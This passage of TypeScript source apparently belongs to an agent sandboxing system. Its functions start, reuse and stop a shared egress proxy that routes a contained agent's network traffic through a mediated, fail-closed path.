 *  (`--unshare-net`), never to raw unmediated network (fail-closed, invariant #3). Callers gate this on an
 *  ISOLATING backend + `canNetwork:true`; on a passthrough there is nothing to steer, so they skip it.
 *  P-SANDBOX.21 (ADR-0826 amendment 2): calls are serialized, so lanes starting together get the one proxy (two
 *  overlapping starts bound two sets of listeners and kept the second), and a start that fails half way (the DNS
 *  listener bound, the HTTP port taken) closes what it bound before the next caller tries. */
export function ensureEgressProxy(o: { host?: string; dnsPort?: number; httpPort?: number; onEvent?: (e: ProxyEvent) => void } = {}): Promise<EgressProxyEndpoint | null> {
  const next = starting.then(async (): Promise<EgressProxyEndpoint | null> => {
    let proxy: EgressProxy | null = null;
    try {
      // The first caller's audit sink wins (one proxy per process); a later call just reuses it.
      if (!shared) shared = new EgressProxy({ onEvent: o.onEvent });
      if (shared.running()) return shared.endpoint();
      proxy = shared;
      return await proxy.start(o);
    } catch {
      shared = null;
      await proxy?.stop().catch(() => { /* nothing more to release */ });
      return null;
    }
  });
  starting = next;
  return next;
}

/** The shared proxy's HTTP URL when it is running, else null. Never starts one: P-SANDBOX.17's git broker
 *  sends the contained agent's network git through the proxy that session already uses, or refuses. */
export function runningEgressProxyUrl(): string | null {
  return shared?.running() ? shared.endpoint()?.httpProxyUrl ?? null : null;
}

/** Stop + clear the shared proxy (used by shutdown paths and tests). */
export async function stopEgressProxy(): Promise<void> {
  if (shared) {
    await shared.stop();
    shared = null;
  }
}
